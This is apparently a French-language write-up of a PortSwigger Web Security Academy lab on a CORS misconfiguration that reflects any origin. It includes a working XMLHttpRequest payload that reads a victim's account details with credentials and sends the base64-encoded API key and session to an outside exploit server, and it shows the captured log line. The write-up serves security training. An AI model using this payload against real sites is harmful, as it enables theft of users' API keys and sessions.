---
icon: shuffle
---

# CORS — réflexion basique de l’origine

### CORS vulnerability with basic origin reflection

{% embed url="https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack" %}

Exploiter une configuration CORS trop permissive (le serveur fait confiance à n’importe quelle origine) pour récupérer la clé API de l’administrateur via une requête cross-origin avec `credentials` et envoyer la réponse vers notre serveur d’exploit. L’exercice est résolu quand la clé API administrateur est soumise à l’exploit server.

<figure><img src="../../.gitbook/assets/{E93C2481-C3DD-4491-9718-04255A525A5E}.png" alt=""><figcaption></figcaption></figure>

* Identifiants fournis pour se connecter : `wiener:peter`.
* Le code côté page récupère la clé API depuis `/accountDetails` et l’affiche :

```javascript
<script>
 fetch('/accountDetails', {credentials:'include'})
  .then(r => r.json())
  .then(j => document.getElementById('apikey').innerText = j.apikey)
</script>
```

<figure><img src="../../.gitbook/assets/{5B981217-EB8B-46B6-866E-BF2EE614164B}.png" alt=""><figcaption></figcaption></figure>

Les en-têtes indiquent `Access-Control-Allow-Credentials: true` (le serveur accepte les requêtes avec cookies/credentials).

<figure><img src="../../.gitbook/assets/{71DD19DE-AF24-4A33-9628-97AF33D459CA}.png" alt=""><figcaption></figcaption></figure>

* En testant une requête avec l’en-tête `Origin: jord4n.pro`, la réponse est retournée (l’origine réfléchie est acceptée).

```javascript
Origin: jord4n.pro
```

* Le serveur reflète/autorise l’origine envoyée, donc une page contrôlée par l’attaquant peut effectuer une `XMLHttpRequest` ou `fetch` vers `/accountDetails` en incluant les cookies de la victime (`withCredentials = true`) et récupérer la réponse JSON contenant la clé API.

<figure><img src="../../.gitbook/assets/{8E97639D-16A3-4758-BB50-FD30CC1BD87E}.png" alt=""><figcaption></figcaption></figure>

```javascript
<script>
  var req=new XMLHttpRequests();
  req.open("GET", "https://0a9d00860350062c82d5244e009500e7.web-security-academy.net/accountDetails", true);
  req.withCredentials = true;
  req.send();
</script>
```

<figure><img src="../../.gitbook/assets/{90E8F329-5B26-4B3B-BB2C-426417A091F1}.png" alt="" width="483"><figcaption></figcaption></figure>

Une fois la réponse lue, on peut la transmettre au serveur d’exploit (par ex. en encodant en base64) pour la récolte.

```javascript
<script>
  var req=new XMLHttpRequest();
  req.onload = function(){
     location = "https://exploit-0aca00f703c106bc82ac23560133003f.exploit-server.net/?apiKey=" + btoa(req.responseText);
};
  req.open("GET", "https://0a9d00860350062c82d5244e009500e7.web-security-academy.net/accountDetails", true);
  req.withCredentials = true;
  req.send();
</script>
```

<figure><img src="../../.gitbook/assets/{34B08A80-EEF4-46A7-9741-E8D38F8DB848}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```
10.0.3.6        2025-10-29 20:19:37 +0000 "GET /?apiKey=ewogICJ1c2VybmFtZSI6ICJhZG1pbmlzdHJhdG9yIiwKICAiZW1haWwiOiAiIiwKICAiYXBpa2V5IjogIjg2cWk4Mnh2TUdDOUdyV2dYY1RPdUN4bnVCQU9Gd3VEIiwKICAic2Vzc2lvbnMiOiBbCiAgICAiS240MzN2QVpqWU1WUTZTUE1JTmx4YzY5aHFjNVg1M24iCiAgXQp9 HTTP/1.1" 200 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
```
{% endcode %}

Le serveur d’exploit a reçu une requête GET contenant la réponse encodée, par exemple :

<figure><img src="../../.gitbook/assets/{BCA617FC-24D1-4D74-A8E9-063DEC8A4C3C}.png" alt=""><figcaption></figcaption></figure>
